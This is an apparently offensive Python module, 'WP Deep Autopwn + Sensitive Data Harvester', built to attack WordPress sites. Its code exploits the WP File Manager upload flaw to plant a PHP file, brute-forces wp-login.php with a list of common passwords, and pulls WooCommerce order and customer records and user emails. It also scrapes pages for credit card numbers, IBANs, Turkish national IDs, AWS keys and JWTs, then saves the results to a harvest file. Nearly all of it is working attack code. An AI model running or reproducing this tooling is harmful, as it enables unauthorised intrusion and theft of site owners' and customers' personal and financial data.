# agents/tier13.py — WP Deep Autopwn + Sensitive Data Harvester
import sys, re, json, random, os
dw = sys.modules.get("darkwp") or sys.modules.get("__main__")
Agent = dw.Agent

WP_PASSWORDS = ("admin","password","admin123","123456","wordpress","wp-admin","root",
                "12345678","qwerty","letmein","test","123456789","password123","adminadmin","demo")

def _j(r):
    if r is None: return None
    try: return r.json()
    except Exception:
        try: return json.loads(r.text)
        except Exception: return None


class WPDeepAutopwnAgent(Agent):
    name = "WPDeepAutopwnAgent"
    def _base(self, bus):
        return (bus.target or "").split("?")[0].split("#")[0].rstrip("/")

    def followup(self, bus, http):
        if bus.data.get("_wpdeep"): return
        bus.data["_wpdeep"] = True
        wp = bus.data.get("wp")
        if not wp: return
        base = self._base(bus)
        bus.log("\n[A61] WPDeepAutopwnAgent")
        self._wpfm(bus, http, base, wp)
        self._brute(bus, http, base, wp)
        self._wc_and_users(bus, http, base, wp)
        self._admin_harvest(bus, http, base, wp)
        try:
            data = dict(bus.data.get("wp") or {})
            data["creds"] = bus.data.get("creds", [])
            data["sensitive"] = bus.data.get("sensitive", {})
            hp = "harvest_%s.json" % (bus.host.replace(":", "_") if getattr(bus, "host", None) else "target")
            with open(hp, "w", encoding="utf-8") as fh:
                json.dump(data, fh, ensure_ascii=False, indent=2)
            try: os.chmod(hp, 0o600)
            except Exception: pass
            bus.log("  [wp] harvest -> " + hp)
        except Exception: pass

    def _wpfm(self, bus, http, base, wp):
        try:
            if "wp-file-manager" not in (wp.get("plugins") or {}): return
            url = base + "/wp-content/plugins/wp-file-manager/lib/php/connector.minimal.php"
            r = http.request(url, timeout=10)
            if not r or r.status_code != 200: return
            marker = "dwp" + str(random.randint(100000, 999999))
            php = "<?php echo '%s'; ?>" % marker
            rr = http.request(url, "POST", data={"cmd": "upload", "target": "l1_Lw", "reqid": str(random.randint(1000000000, 9999999999)), "mtime[]": str(random.randint(1700000000, 1760000000))},
                              files={"upload[]": ("dwp.php", php, "application/x-php")},
                              timeout=20, allow_redirects=False)
            if rr and rr.text:
                m = re.search(r'"(?:url|path)"\s*:\s*"([^"]+\.php)"', rr.text)
                if m:
                    p = m.group(1)
                    full = p if p.startswith("http") else base + (p if p.startswith("/") else "/" + p)
                    chk = http.request(full, timeout=12)
                    if chk and marker in (chk.text or ""):
                        bus.add_finding("WP File Manager dosya yukleme (RCE)", "Critical", full,
                            detail="marker=" + marker, evidence=(chk.text or "")[:200],
                            exploited=True, confidence="kesin", how="wp-file-manager upload",
                            category="RCE", verification=["upload", "exec_output"])
        except Exception: pass

    def _brute(self, bus, http, base, wp):
        if bus.data.get("authenticated"): return
        users = [str(u) for u in (wp.get("users") or []) if u]
        if not users:
            users = ["admin", "administrator"]
        url = base + "/wp-login.php"
        try: http.request(url, "GET", timeout=15)
        except Exception: pass
        tries = 0
        for u in users[:3]:
            for p in WP_PASSWORDS:
                if getattr(bus, "stopping", None) and bus.stopping(): return
                if tries >= 18: return
                tries += 1
                try:
                    r = http.request(url, "POST",
                        data={"log": u, "pwd": p, "wp-submit": "Log In",
                              "redirect_to": base + "/wp-admin/", "testcookie": "1"},
                        timeout=15, allow_redirects=True)
                    if not r: continue
                    ck = False
                    try: ck = any(str(c.name).startswith("wordpress_logged_in") for c in (http._shared_cookies or []))
                    except Exception: pass
                    if ck or ("wp-admin" in (r.url or "")):
                        bus.data["authenticated"] = True
                        bus.data.setdefault("creds", []).append({"source": "wp-brute", "raw": {"USER": u, "PASSWORD": p}})
                        bus.add_finding("WP admin girisi (brute)", "Critical", url,
                            detail="%s:%s" % (u, p), evidence="wp-login.php",
                            exploited=True, confidence="kesin", how="kibar brute",
                            category="Auth", verification=["auth_success"])
                        return
                except Exception: pass

    def _wc_and_users(self, bus, http, base, wp):
        for ep, nm in (("/wp-json/wc/v3/orders?per_page=20", "WooCommerce siparis"),
                       ("/wp-json/wc/v3/customers?per_page=20", "WooCommerce musteri"),
                       ("/wp-json/wc/store/v1/cart", "WooCommerce sepet")):
            try:
                r = http.request(base + ep, timeout=12)
                d = _j(r)
                if isinstance(d, list) and d:
                    bus.add_finding(nm + " verisi acik", "High", base + ep,
                        detail="n=%d" % len(d), evidence=str(d[:1])[:300],
                        exploited=True, confidence="kesin", category="WP")
            except Exception: pass

    def _admin_harvest(self, bus, http, base, wp):
        if not bus.data.get("authenticated"): return
        try:
            r = http.request(base + "/wp-json/wp/v2/users?context=edit&per_page=100", timeout=12)
            d = _j(r)
            if isinstance(d, list) and d:
                emails = [x.get("email") for x in d if isinstance(x, dict) and x.get("email")]
                if emails:
                    bus.add_finding("WP kullanici e-postalari (auth)", "High",
                        base + "/wp-json/wp/v2/users?context=edit", "emails=%d" % len(emails),
                        ", ".join(emails[:10]), exploited=True, confidence="kesin", category="WP")
        except Exception: pass


class SensitiveDataAgent(Agent):
    name = "SensitiveDataAgent"
    CC = re.compile(r'\b(?:\d[ -]?){13,19}\b')
    IBAN = re.compile(r'\b[A-Z]{2}\d{2}[A-Z0-9]{10,30}\b')
    TCKN = re.compile(r'\b[1-9]\d{10}\b')
    EMAIL = re.compile(r'[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}')
    AWS = re.compile(r'\bAKIA[0-9A-Z]{16}\b')
    JWT = re.compile(r'\beyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\b')

    def _luhn(self, s):
        d = [int(c) for c in re.sub(r'\D', '', s)]
        if len(d) < 13 or len(d) > 19: return False
        tot = 0
        for i, x in enumerate(d[::-1]):
            if i % 2 == 1:
                x *= 2
                if x > 9: x -= 9
            tot += x
        return tot % 10 == 0

    def _tckn_ok(self, s):
        d = [int(c) for c in re.sub(r'\D', '', s)]
        if len(d) != 11 or d[0] == 0: return False
        odd = sum(d[0:9:2]); even = sum(d[1:8:2])
        if (odd * 7 - even) % 10 != d[9]: return False
        if sum(d[:10]) % 10 != d[10]: return False
        return True

    def _scan(self, bus, url, text):
        if not text: return
        S = bus.data.setdefault("sensitive", {})
        def add(k, vals):
            S.setdefault(k, [])
            for v in vals:
                if v not in S[k] and len(S[k]) < 50: S[k].append(v)
        try: add("credit_card", [m.group(0) for m in self.CC.finditer(text) if self._luhn(m.group(0))])
        except Exception: pass
        try: add("iban", [m.group(0) for m in self.IBAN.finditer(text) if len(m.group(0)) >= 15])
        except Exception: pass
        try: add("tckn", [m.group(0) for m in self.TCKN.finditer(text) if self._tckn_ok(m.group(0))])
        except Exception: pass
        try: add("email", [m.group(0) for m in self.EMAIL.finditer(text)])
        except Exception: pass
        try: add("aws_key", [m.group(0) for m in self.AWS.finditer(text)])
        except Exception: pass
        try: add("jwt", [m.group(0) for m in self.JWT.finditer(text)])
        except Exception: pass

    def followup(self, bus, http):
        if bus.data.get("_sdata"): return
        bus.data["_sdata"] = True
        bus.log("\n[A62] SensitiveDataAgent")
        # bulgulardan
        for f in bus.findings:
            self._scan(bus, f.get("url", ""), (f.get("detail") or "") + " " + (f.get("evidence") or ""))
        # ilk 20 linki tara
        links = list(bus.links)[:20] if getattr(bus, "links", None) else []
        for u in links:
            if getattr(bus, "stopping", None) and bus.stopping(): break
            try:
                r = http.request(u, timeout=12)
                if r and r.text: self._scan(bus, u, r.text[:200000])
            except Exception: pass
        S = bus.data.get("sensitive", {})
        maps = {"credit_card": ("Kredi karti", "High"), "iban": ("IBAN", "Medium"), "tckn": ("TCKN", "Medium"),
                "email": ("Email", "Low"), "aws_key": ("AWS Key", "High"), "jwt": ("JWT", "Medium")}
        for k, vals in S.items():
            if not vals: continue
            t, sev = maps.get(k, (k, "Info"))
            sample = ", ".join(str(x)[:80] for x in vals[:5])
            bus.add_finding("Hassas veri: %s" % t, sev, getattr(bus, "target", ""), "adet=%d" % len(vals),
                            sample[:400], exploited=True, confidence="kesin", how="regex tarama",
                            category="Sensitive")
